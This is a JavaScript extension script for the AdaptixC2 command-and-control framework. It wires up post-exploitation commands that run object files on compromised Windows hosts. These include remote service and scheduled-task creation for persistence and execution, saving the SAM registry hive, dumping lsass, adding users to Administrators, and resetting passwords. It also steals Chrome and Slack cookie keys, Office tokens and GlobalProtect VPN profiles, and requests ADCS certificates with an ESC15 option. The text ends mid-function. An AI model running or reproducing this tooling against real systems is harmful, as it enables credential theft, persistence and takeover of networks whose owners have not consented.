// ========================================
// Remote Operations BOF Extension for AdaptixC2
// Converted from Cobalt Strike .cna format
// ========================================

var metadata = {
    name: "Remote-BOF",
    description: "BOF implementations for Windows remote operations"
};

// ========================================
// Service Control Commands
// ========================================

var cmd_sc_description = ax.create_command("sc_description", "Sets the description of an existing service", "sc_description MyService \"Service Description\"");
cmd_sc_description.addArgString("svcname", true, "Name of the existing service");
cmd_sc_description.addArgString("description", true, "New description of the service");
cmd_sc_description.addArgString("hostname", "Host to run the command on (default: the local system)", "");
cmd_sc_description.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let description = parsed_json["description"];
    let hostname = parsed_json["hostname"];

    let bof_params = ax.bof_pack("cstr,cstr,cstr", [hostname, svcname, description]);
    let bof_path = ax.script_dir() + "sc_description/sc_description." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Set service description");
});

var cmd_sc_config = ax.create_command("sc_config", "Configures an existing service", "sc_config MyService C:\\\\Windows\\\\System32\\\\cmd.exe 1 3");
cmd_sc_config.addArgString("svcname", true, "Name of the existing service to configure");
cmd_sc_config.addArgString("binpath", true, "Binary path the service executes");
cmd_sc_config.addArgString("errormode", true, "Error mode: 0 = ignore errors, 1 = normal logging, 2 = log severe errors, 3 = log critical errors");
cmd_sc_config.addArgString("startmode", true, "Start mode: 2 = auto start, 3 = on demand start, 4 = disabled");
cmd_sc_config.addArgString("hostname", "Host to run the command on (default: the local system)", "");
cmd_sc_config.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let binpath = parsed_json["binpath"];
    let errormode = parseInt(parsed_json["errormode"], 10);
    let startmode = parseInt(parsed_json["startmode"], 10);
    let hostname = parsed_json["hostname"];

    if (isNaN(errormode) || errormode < 0 || errormode > 3) {
        throw new Error("errormode must be 0 (ignore), 1 (normal), 2 (severe) or 3 (critical)");
    }
    if (isNaN(startmode) || startmode < 2 || startmode > 4) {
        throw new Error("startmode must be 2 (auto), 3 (on demand) or 4 (disabled)");
    }

    let bof_params = ax.bof_pack("cstr,cstr,cstr,short,short", [hostname, svcname, binpath, errormode, startmode]);
    let bof_path = ax.script_dir() + "sc_config/sc_config." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Configure service");
});

var cmd_sc_failure = ax.create_command("sc_failure", "Changes the actions taken when an existing service fails", "sc_failure MyService 86400 \"\" \"\" 2 \"3/5000/2/800\"");
cmd_sc_failure.addArgString("svcname", true, "Name of the existing service");
cmd_sc_failure.addArgString("resetperiod", true, "Seconds without a failure after which the failure count resets to 0 (use together with actions)");
cmd_sc_failure.addArgString("rebootmsg", true, "Message broadcast before rebooting on failure (\"\" for none)");
cmd_sc_failure.addArgString("command", true, "Command line run on failure (\"\" for none)");
cmd_sc_failure.addArgString("numactions", true, "Number of actions in actions (3/5000/2/800 is 2 actions)");
cmd_sc_failure.addArgString("actions", true, "action/delay-ms pairs separated by /, e.g. 3/5000/2/800. Actions: 0 = none, 1 = restart the service, 2 = reboot, 3 = run the command (\"\" for none)");
cmd_sc_failure.addArgString("hostname", "Host to run the command on (default: the local system)", "");
cmd_sc_failure.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let resetperiod = parseInt(parsed_json["resetperiod"]);
    let rebootmsg = parsed_json["rebootmsg"];
    let command = parsed_json["command"];
    let numactions = parseInt(parsed_json["numactions"]);
    let actions = parsed_json["actions"];
    let hostname = parsed_json["hostname"];

    let bof_params = ax.bof_pack("cstr,cstr,int,cstr,cstr,short,cstr", [hostname, svcname, resetperiod, rebootmsg, command, numactions, actions]);
    let bof_path = ax.script_dir() + "sc_failure/sc_failure." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Set service failure actions");
});

var cmd_sc_create = ax.create_command("sc_create", "Creates a new service", "sc_create MyService \"My Service\" C:\\\\Windows\\\\System32\\\\cmd.exe \"Description\" 1 3");
cmd_sc_create.addArgString("svcname", true, "Name of the service to create");
cmd_sc_create.addArgString("displayname", true, "Display name of the service");
cmd_sc_create.addArgString("binpath", true, "Binary path the service executes");
cmd_sc_create.addArgString("description", true, "Description of the service");
cmd_sc_create.addArgString("errormode", true, "Error mode: 0 = ignore errors, 1 = normal logging, 2 = log severe errors, 3 = log critical errors");
cmd_sc_create.addArgString("startmode", true, "Start mode: 2 = auto start, 3 = on demand start, 4 = disabled");
cmd_sc_create.addArgString("type", "Service type: 1 = file system driver, 2 = kernel driver, 3 = own process, 4 = shared process", "3");
cmd_sc_create.addArgString("hostname", "Host to run the command on (default: the local system)", "");
cmd_sc_create.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let displayname = parsed_json["displayname"];
    let binpath = parsed_json["binpath"];
    let description = parsed_json["description"];
    let errormode = parseInt(parsed_json["errormode"], 10);
    let startmode = parseInt(parsed_json["startmode"], 10);
    let svctype = parseInt(parsed_json["type"], 10);
    let hostname = parsed_json["hostname"];

    if (isNaN(errormode) || errormode < 0 || errormode > 3) {
        throw new Error("errormode must be 0 (ignore), 1 (normal), 2 (severe) or 3 (critical)");
    }
    if (isNaN(startmode) || startmode < 2 || startmode > 4) {
        throw new Error("startmode must be 2 (auto), 3 (on demand) or 4 (disabled)");
    }
    if (isNaN(svctype) || svctype < 1 || svctype > 4) {
        throw new Error("type must be 1 (file system driver), 2 (kernel driver), 3 (own process) or 4 (shared process)");
    }

    let servicetypes = {"1": 0x02, "2": 0x01, "3": 0x10, "4": 0x20};
    let type_val = servicetypes[svctype.toString()] || 0x10;

    let bof_params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr,short,short,short", [hostname, svcname, binpath, displayname, description, errormode, startmode, type_val]);
    let bof_path = ax.script_dir() + "sc_create/sc_create." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Create service");
});

var cmd_sc_delete = ax.create_command("sc_delete", "Deletes a service", "sc_delete MyService");
cmd_sc_delete.addArgString("svcname", true, "Name of the service to delete");
cmd_sc_delete.addArgString("hostname", "Host to run the command on (default: the local system)", "");
cmd_sc_delete.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let hostname = parsed_json["hostname"];

    let bof_params = ax.bof_pack("cstr,cstr", [hostname, svcname]);
    let bof_path = ax.script_dir() + "sc_delete/sc_delete." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Delete service");
});

var cmd_sc_stop = ax.create_command("sc_stop", "Stops a service", "sc_stop MyService");
cmd_sc_stop.addArgString("svcname", true, "Name of the service to stop");
cmd_sc_stop.addArgString("hostname", "Host to run the command on (default: the local system)", "");
cmd_sc_stop.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let hostname = parsed_json["hostname"];

    let bof_params = ax.bof_pack("cstr,cstr", [hostname, svcname]);
    let bof_path = ax.script_dir() + "sc_stop/sc_stop." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Stop service");
});

var cmd_sc_start = ax.create_command("sc_start", "Starts a service", "sc_start MyService");
cmd_sc_start.addArgString("svcname", true, "Name of the service to start");
cmd_sc_start.addArgString("hostname", "Host to run the command on (default: the local system)", "");
cmd_sc_start.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let hostname = parsed_json["hostname"];

    let bof_params = ax.bof_pack("cstr,cstr", [hostname, svcname]);
    let bof_path = ax.script_dir() + "sc_start/sc_start." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Start service");
});

// ========================================
// Registry Commands
// ========================================

// Base64 for an array of byte values (bof_pack "bytes" takes base64).
function bytes_base64(bytes) {
    const table = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let out = "";
    for (let i = 0; i < bytes.length; i += 3) {
        let n = (bytes[i] << 16) | ((bytes[i + 1] || 0) << 8) | (bytes[i + 2] || 0);
        out += table[(n >> 18) & 63] + table[(n >> 12) & 63];
        out += (i + 1 < bytes.length) ? table[(n >> 6) & 63] : "=";
        out += (i + 2 < bytes.length) ? table[n & 63] : "=";
    }
    return out;
}

var cmd_reg_set = ax.create_command("reg_set", "Creates or sets a registry key or value", "reg_set HKLM Software\\\\Test MyValue REG_SZ Data");
cmd_reg_set.addArgString("hive", true, "Registry hive: HKLM, HKCU, HKU, HKCR, or HKCU_LOCAL_IMP (the impersonated user's HKCU, local only)");
cmd_reg_set.addArgString("key", true, "Registry key path");
cmd_reg_set.addArgString("value", true, "Value name (\"\" for the key's default value)");
cmd_reg_set.addArgString("type", true, "Value type: REG_SZ, REG_EXPAND_SZ, REG_BINARY, REG_DWORD, REG_MULTI_SZ or REG_QWORD");
cmd_reg_set.addArgString("data", true, "Data to store. REG_BINARY: path of a local file whose contents are stored. REG_MULTI_SZ: strings separated by |. REG_DWORD/REG_QWORD: a number below 2^32");
cmd_reg_set.addArgString("hostname", "Host to run the command on (default: the local system)", "");
cmd_reg_set.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let hive_str = parsed_json["hive"];
    let key = parsed_json["key"];
    let value = parsed_json["value"];
    let type_str = parsed_json["type"];
    let data = parsed_json["data"];

    let reghives = {"HKCR": 0, "HKCU": 1, "HKLM": 2, "HKU": 3, "HKCU_LOCAL_IMP": 4};
    let regtypes = {"REG_SZ": 1, "REG_EXPAND_SZ": 2, "REG_BINARY": 3, "REG_DWORD": 4, "REG_MULTI_SZ": 7, "REG_QWORD": 11};

    if (!(hive_str in reghives)) {
        throw new Error("Invalid registry hive: " + hive_str);
    }
    if (!(type_str in regtypes)) {
        throw new Error("Invalid registry type: " + type_str);
    }

    let hive = reghives[hive_str];
    let type = regtypes[type_str];

    if (hive_str === "HKCU_LOCAL_IMP" && hostname) {
        throw new Error("HKCU_LOCAL_IMP works on the local system only");
    }

    // The BOF reads the data as a byte buffer for every type.
    let bof_params;
    if (type_str === "REG_DWORD" || type_str === "REG_QWORD") {
        // 4 bytes little-endian; the BOF widens REG_QWORD to 8 bytes.
        let number = Number(data);
        if (!Number.isInteger(number) || number < 0 || number > 0xFFFFFFFF) {
            throw new Error(type_str + " data must be a whole number from 0 to 4294967295");
        }
        let bytes = [number & 0xFF, (number >>> 8) & 0xFF, (number >>> 16) & 0xFF, (number >>> 24) & 0xFF];
        bof_params = ax.bof_pack("cstr,int,cstr,cstr,int,bytes", [hostname, hive, key, value, type, bytes_base64(bytes)]);
    } else if (type_str === "REG_BINARY") {
        let value_packed = ax.file_read(data);
        if (value_packed.length === 0) {
            throw new Error("Failed to read REG_BINARY data file: " + data);
        }
        bof_params = ax.bof_pack("cstr,int,cstr,cstr,int,bytes", [hostname, hive, key, value, type, value_packed]);
    } else if (type_str === "REG_MULTI_SZ") {
        // Each string null-terminated, then an empty string to end the list.
        let bytes = [];
        for (let part of data.split("|")) {
            for (let i = 0; i < part.length; i++)
                bytes.push(part.charCodeAt(i) & 0xFF);
            bytes.push(0);
        }
        bytes.push(0);
        bof_params = ax.bof_pack("cstr,int,cstr,cstr,int,bytes", [hostname, hive, key, value, type, bytes_base64(bytes)]);
    } else {
        bof_params = ax.bof_pack("cstr,int,cstr,cstr,int,cstr", [hostname, hive, key, value, type, data]);
    }

    let bof_path = ax.script_dir() + "reg_set/reg_set." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Set registry value");
});

var cmd_reg_delete = ax.create_command("reg_delete", "Deletes a registry key or value", "reg_delete HKLM Software\\\\Test MyValue");
cmd_reg_delete.addArgString("hive", true, "Registry hive: HKLM, HKCU, HKU, HKCR, or HKCU_LOCAL_IMP (the impersonated user's HKCU, local only)");
cmd_reg_delete.addArgString("regpath", true, "Registry key path (the whole key is deleted when regvalue is not given)");
cmd_reg_delete.addArgString("regvalue", "Value to delete; omit to delete the whole key", "");
cmd_reg_delete.addArgString("hostname", "Host to run the command on (default: the local system)", "");
cmd_reg_delete.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let hive_str = parsed_json["hive"];
    let regpath = parsed_json["regpath"];
    let regvalue = parsed_json["regvalue"];

    let reghives = {"HKCR": 0, "HKCU": 1, "HKLM": 2, "HKU": 3, "HKCU_LOCAL_IMP": 4};

    if (!(hive_str in reghives)) {
        throw new Error("Invalid registry hive: " + hive_str);
    }

    let hive = reghives[hive_str];
    let delkey = (regvalue === "") ? 1 : 0;

    let bof_params = ax.bof_pack("cstr,int,cstr,cstr,int", [hostname, hive, regpath, regvalue, delkey]);
    let bof_path = ax.script_dir() + "reg_delete/reg_delete." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Delete registry key/value");
});

var cmd_reg_save = ax.create_command("reg_save", "Saves a registry path and all its subkeys to a file on the target (clean it up afterwards)", "reg_save HKLM SAM C:\\\\temp\\\\sam.hive");
cmd_reg_save.addArgString("hive", true, "Registry hive: HKLM, HKCU, HKU, HKCR, or HKCU_LOCAL_IMP (the impersonated user's HKCU, local only)");
cmd_reg_save.addArgString("regpath", true, "Registry path to save");
cmd_reg_save.addArgString("fileout", true, "Output file on the target");
cmd_reg_save.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hive_str = parsed_json["hive"];
    let regpath = parsed_json["regpath"];
    let fileout = parsed_json["fileout"];

    let reghives = {"HKCR": 0, "HKCU": 1, "HKLM": 2, "HKU": 3, "HKCU_LOCAL_IMP": 4};

    if (!(hive_str in reghives)) {
        throw new Error("Invalid registry hive: " + hive_str);
    }

    let hive = reghives[hive_str];

    let bof_params = ax.bof_pack("cstr,cstr,int", [regpath, fileout, hive]);
    let bof_path = ax.script_dir() + "reg_save/reg_save." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Save registry hive");
});

// ========================================
// Scheduled Task Commands
// ========================================

var cmd_schtaskscreate = ax.create_command("schtaskscreate", "Creates or updates a scheduled task from an XML task definition", "schtaskscreate \\\\MyTask SYSTEM CREATE task.xml  |  schtaskscreate \\\\MyTask PASSWORD CREATE task.xml -u CORP\\\\svc -p Pass123");
cmd_schtaskscreate.addArgString("taskpath", true, "Path of the task to create, e.g. \\\\MyTask");
cmd_schtaskscreate.addArgString("usermode", true, "Account the task runs as (case sensitive): USER = current user, XML = principal in the XML, SYSTEM = Local System, PASSWORD = the -u/-p credentials");
cmd_schtaskscreate.addArgString("forcemode", true, "Case sensitive: CREATE = fail if the task exists, UPDATE = update an existing task");
cmd_schtaskscreate.addArgString("xmlfile", true, "Local path of the task XML (Task Scheduler schema)");
cmd_schtaskscreate.addArgString("hostname", "Host to create the task on (default: the local system)", "");
cmd_schtaskscreate.addArgFlagString("-u", "username", "Run-as user (USERMODE PASSWORD)", "");
cmd_schtaskscreate.addArgFlagString("-p", "password", "Run-as password (USERMODE PASSWORD)", "");
cmd_schtaskscreate.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let username = parsed_json["username"] || "";
    let password = parsed_json["password"] || "";
    let taskpath = parsed_json["taskpath"];
    let usermode = parsed_json["usermode"];
    let forcemode = parsed_json["forcemode"];
    let xmlfile = parsed_json["xmlfile"];

    let mode;
    if (usermode === "USER") mode = 0;
    else if (usermode === "SYSTEM") mode = 1;
    else if (usermode === "XML") mode = 2;
    else if (usermode === "PASSWORD") mode = 3;
    else {
        throw new Error("USERMODE must be USER, SYSTEM, XML, or PASSWORD");
    }
    if (mode === 3 && !username) {
        throw new Error("USERMODE PASSWORD needs -u <username> and -p <password>");
    }

    let force;
    if (forcemode === "CREATE") force = 0;
    else if (forcemode === "UPDATE") force = 1;
    else {
        throw new Error("FORCEMODE must be CREATE or UPDATE");
    }

    let xmldata = ax.file_read(xmlfile);
    if (xmldata.length === 0) {
        throw new Error("Failed to read XML file: " + xmlfile);
    }

    // Order matches the BOF: hostname, username, password, taskpath, xml, mode, force.
    let bof_params = ax.bof_pack("wstr,wstr,wstr,wstr,wstr,int,int", [hostname, username, password, taskpath, xmldata, mode, force]);
    let bof_path = ax.script_dir() + "schtaskscreate/schtaskscreate." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Create scheduled task");
});

var cmd_schtasksdelete = ax.create_command("schtasksdelete", "Deletes a scheduled task or an empty task folder", "schtasksdelete \\\\MyTask TASK");
cmd_schtasksdelete.addArgString("taskname", true, "Full path of the task or folder, e.g. \\\\Microsoft\\\\Windows\\\\MUI\\\\LpRemove");
cmd_schtasksdelete.addArgString("type", true, "TASK or FOLDER (a folder must be empty)");
cmd_schtasksdelete.addArgString("hostname", "Host to run the command on (default: the local system)", "");
cmd_schtasksdelete.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let taskname = parsed_json["taskname"];
    let type = parsed_json["type"];

    let isfolder;
    if (type === "TASK") isfolder = 0;
    else if (type === "FOLDER") isfolder = 1;
    else {
        throw new Error("TYPE must be TASK or FOLDER");
    }

    let bof_params = ax.bof_pack("wstr,wstr,int", [hostname, taskname, isfolder]);
    let bof_path = ax.script_dir() + "schtasksdelete/schtasksdelete." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Delete scheduled task");
});

var cmd_schtasksstop = ax.create_command("schtasksstop", "Stops a scheduled task", "schtasksstop \\\\MyTask");
cmd_schtasksstop.addArgString("taskname", true, "Full path of the task, e.g. \\\\Microsoft\\\\Windows\\\\MUI\\\\LpRemove");
cmd_schtasksstop.addArgString("hostname", "Host to run the command on (default: the local system)", "");
cmd_schtasksstop.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let taskname = parsed_json["taskname"];

    let bof_params = ax.bof_pack("wstr,wstr", [hostname, taskname]);
    let bof_path = ax.script_dir() + "schtasksstop/schtasksstop." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Stop scheduled task");
});

var cmd_schtasksrun = ax.create_command("schtasksrun", "Runs a scheduled task", "schtasksrun \\\\MyTask");
cmd_schtasksrun.addArgString("taskname", true, "Full path of the task, e.g. \\\\Microsoft\\\\Windows\\\\MUI\\\\LpRemove");
cmd_schtasksrun.addArgString("hostname", "Host to run the command on (default: the local system)", "");
cmd_schtasksrun.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let taskname = parsed_json["taskname"];

    let bof_params = ax.bof_pack("wstr,wstr", [hostname, taskname]);
    let bof_path = ax.script_dir() + "schtasksrun/schtasksrun." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Run scheduled task");
});

// ========================================
// Process Commands
// ========================================

var cmd_procdump = ax.create_command("procdump", "Dumps a process with MiniDumpWriteDump (likely to be detected)", "procdump 1234 C:\\\\temp\\\\lsass.dmp");
cmd_procdump.addArgString("pid", true, "Process ID to dump");
cmd_procdump.addArgString("fileout", true, "Output path on the target (delete it afterwards)");
cmd_procdump.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);
    let fileout = parsed_json["fileout"];

    let bof_params = ax.bof_pack("int,wstr", [pid, fileout]);
    let bof_path = ax.script_dir() + "procdump/procdump." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Process dump");
});

var cmd_processlisthandles = ax.create_command("processlisthandles", "Lists open handles in process", "processlisthandles 1234");
cmd_processlisthandles.addArgString("pid", true, "Process ID (you must be able to open the process)");
cmd_processlisthandles.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);

    let bof_params = ax.bof_pack("int", [pid]);
    let bof_path = ax.script_dir() + "ProcessListHandles/ProcessListHandles." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: List process handles");
});

var cmd_processdestroy = ax.create_command("processdestroy", "Closes one handle, or all handles, in a process", "processdestroy 1234 0");
cmd_processdestroy.addArgString("pid", true, "Process ID (you must be able to open the process)");
cmd_processdestroy.addArgString("handleid", "Handle ID to close, 1-65535 (0 = close all handles)", "0");
cmd_processdestroy.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);
    let handleid = parseInt(parsed_json["handleid"]);

    if (handleid < 0 || handleid > 65535) {
        throw new Error("HANDLEID must be 0-65535");
    }

    let bof_params = ax.bof_pack("int,int", [pid, handleid]);
    let bof_path = ax.script_dir() + "ProcessDestroy/ProcessDestroy." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Close process handles");
});

var cmd_suspend = ax.create_command("suspend", "Suspend a process", "suspend 1234");
cmd_suspend.addArgString("pid", true, "Process ID to suspend");
cmd_suspend.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);

    let bof_params = ax.bof_pack("short,int", [1, pid]);
    let bof_path = ax.script_dir() + "suspendresume/suspendresume." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Suspend process");
});

var cmd_resume = ax.create_command("resume", "Resume a process", "resume 1234");
cmd_resume.addArgString("pid", true, "Process ID to resume");
cmd_resume.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);

    let bof_params = ax.bof_pack("short,int", [0, pid]);
    let bof_path = ax.script_dir() + "suspendresume/suspendresume." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Resume process");
});

// ========================================
// User Account Commands
// ========================================

var cmd_enableuser = ax.create_command("enableuser", "Enables and unlocks a user account", "enableuser Administrator DOMAIN");
cmd_enableuser.addArgString("username", true, "User name to enable");
cmd_enableuser.addArgString("domain", true, "Domain of a domain account, or \"\" for a local account");
cmd_enableuser.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let username = parsed_json["username"];
    let domain = parsed_json["domain"];

    let bof_params = ax.bof_pack("wstr,wstr", [domain, username]);
    let bof_path = ax.script_dir() + "enableuser/enableuser." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Enable user account");
});

var cmd_setuserpass = ax.create_command("setuserpass", "Sets a user's password", "setuserpass Administrator P@ssw0rd DOMAIN");
cmd_setuserpass.addArgString("username", true, "User name");
cmd_setuserpass.addArgString("password", true, "New password (must meet the password policy)");
cmd_setuserpass.addArgString("domain", true, "Domain of a domain account, or \"\" for a local account");
cmd_setuserpass.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let username = parsed_json["username"];
    let password = parsed_json["password"];
    let domain = parsed_json["domain"];

    let bof_params = ax.bof_pack("wstr,wstr,wstr", [domain, username, password]);
    let bof_path = ax.script_dir() + "setuserpass/setuserpass." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Set user password");
});

var cmd_addusertogroup = ax.create_command("addusertogroup", "Adds a user to a domain group", "addusertogroup jdoe Administrators \"\" DOMAIN");
cmd_addusertogroup.addArgString("username", true, "User name to add");
cmd_addusertogroup.addArgString("groupname", true, "Group to add the user to");
cmd_addusertogroup.addArgString("server", true, "Computer to make the change on, or \"\" for the local machine");
cmd_addusertogroup.addArgString("domain", true, "Domain of a domain account, or \"\" for a local account");
cmd_addusertogroup.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let username = parsed_json["username"];
    let groupname = parsed_json["groupname"];
    let server = parsed_json["server"];
    let domain = parsed_json["domain"];

    let bof_params = ax.bof_pack("wstr,wstr,wstr,wstr", [domain, server, username, groupname]);
    let bof_path = ax.script_dir() + "addusertogroup/addusertogroup." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Add user to group");
});

var cmd_adduser = ax.create_command("adduser", "Adds a new user to a machine", "adduser newuser P@ssw0rd");
cmd_adduser.addArgString("username", true, "Name of the new user");
cmd_adduser.addArgString("password", true, "Password of the new user");
cmd_adduser.addArgString("server", "Machine to create the user on (default: the local machine)", "");
cmd_adduser.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let username = parsed_json["username"];
    let password = parsed_json["password"];
    let server = parsed_json["server"];

    let bof_params = ax.bof_pack("wstr,wstr,wstr", [username, password, server]);
    let bof_path = ax.script_dir() + "adduser/adduser." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Add user");
});

var cmd_unexpireuser = ax.create_command("unexpireuser", "Sets a user account to never expire", "unexpireuser Administrator DOMAIN");
cmd_unexpireuser.addArgString("username", true, "User name");
cmd_unexpireuser.addArgString("domain", true, "Domain of a domain account, or \"\" for a local account");
cmd_unexpireuser.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let username = parsed_json["username"];
    let domain = parsed_json["domain"];

    let bof_params = ax.bof_pack("wstr,wstr", [domain, username]);
    let bof_path = ax.script_dir() + "unexpireuser/unexpireuser." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Unexpire user");
});

// ========================================
// Credential Extraction Commands
// ========================================

var cmd_chromekey = ax.create_command("chromekey", "Decrypts the Chrome/Edge cookie key; download the Cookies file and decrypt it with Chlonium (github.com/rxwx/chlonium)", "chromekey");
cmd_chromekey.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "chromeKey/chromeKey." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path}`, "Task: Extract Chrome key");
});

var cmd_slackkey = ax.create_command("slackkey", "Decrypts the Slack cookie key; download %APPDATA%\\Slack\\Network\\Cookies to use it", "slackkey");
cmd_slackkey.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "slackKey/slackKey." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path}`, "Task: Extract Slack key");
});

var cmd_office_tokens = ax.create_command("office_tokens", "Searches an Office process's memory for JWT access tokens", "office_tokens 1234");
cmd_office_tokens.addArgString("pid", true, "Process ID of the Office application");
cmd_office_tokens.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);

    let bof_params = ax.bof_pack("int", [pid]);
    let bof_path = ax.script_dir() + "office_tokens/office_tokens." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Extract Office tokens");
});

var cmd_slack_cookie = ax.create_command("slack_cookie", "Searches a Slack process's memory for tokens", "slack_cookie 1234");
cmd_slack_cookie.addArgString("pid", true, "Process ID of Slack");
cmd_slack_cookie.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);

    let bof_params = ax.bof_pack("int", [pid]);
    let bof_path = ax.script_dir() + "slack_cookie/slack_cookie." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Extract Slack cookie");
});

var cmd_global_unprotect = ax.create_command("global_unprotect", "Finds, decrypts and downloads GlobalProtect VPN profiles and HIP settings (no arguments)", "global_unprotect");
cmd_global_unprotect.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "global_unprotect/global_unprotect." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path}`, "Task: Extract Global Protect VPN");
});

// ========================================
// Authentication Commands
// ========================================

var cmd_adcs_request = ax.create_command("adcs_request", "Requests an enrollment certificate from a CA, optionally installing it (arguments are positional)", "adcs_request cert.domain.com\\\\CA");
cmd_adcs_request.addArgString("ca", true, "Certificate authority, e.g. cert.example.org\\\\example-CERT-CA");
cmd_adcs_request.addArgString("template", "Certificate template (\"\" = User or Machine)", "");
cmd_adcs_request.addArgString("subject", "Subject distinguished name (\"\" = current user or machine)", "");
cmd_adcs_request.addArgString("altname", "Alternate subject distinguished name (\"\" = none)", "");
cmd_adcs_request.addArgString("alturl", "SAN URL entry, e.g. to give the alternate subject's SID (\"\" = none)", "");
cmd_adcs_request.addArgString("install", "Install the certificate in the current context: 0 or 1", "0");
cmd_adcs_request.addArgString("machine", "Request a machine certificate instead of a user one: 0 or 1", "0");
cmd_adcs_request.addArgString("app_policy", "Add application policies for client auth and certificate request agent (ESC15): 0 or 1", "0");
cmd_adcs_request.addArgString("dns", "Alternate name type: 1 = DNS name, 0 = UPN", "0");
cmd_adcs_request.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let ca = parsed_json["ca"];
    let template = parsed_json["template"];
    let subject = parsed_json["subject"];
    let altname = parsed_json["altname"];
    let alturl = parsed_json["alturl"];
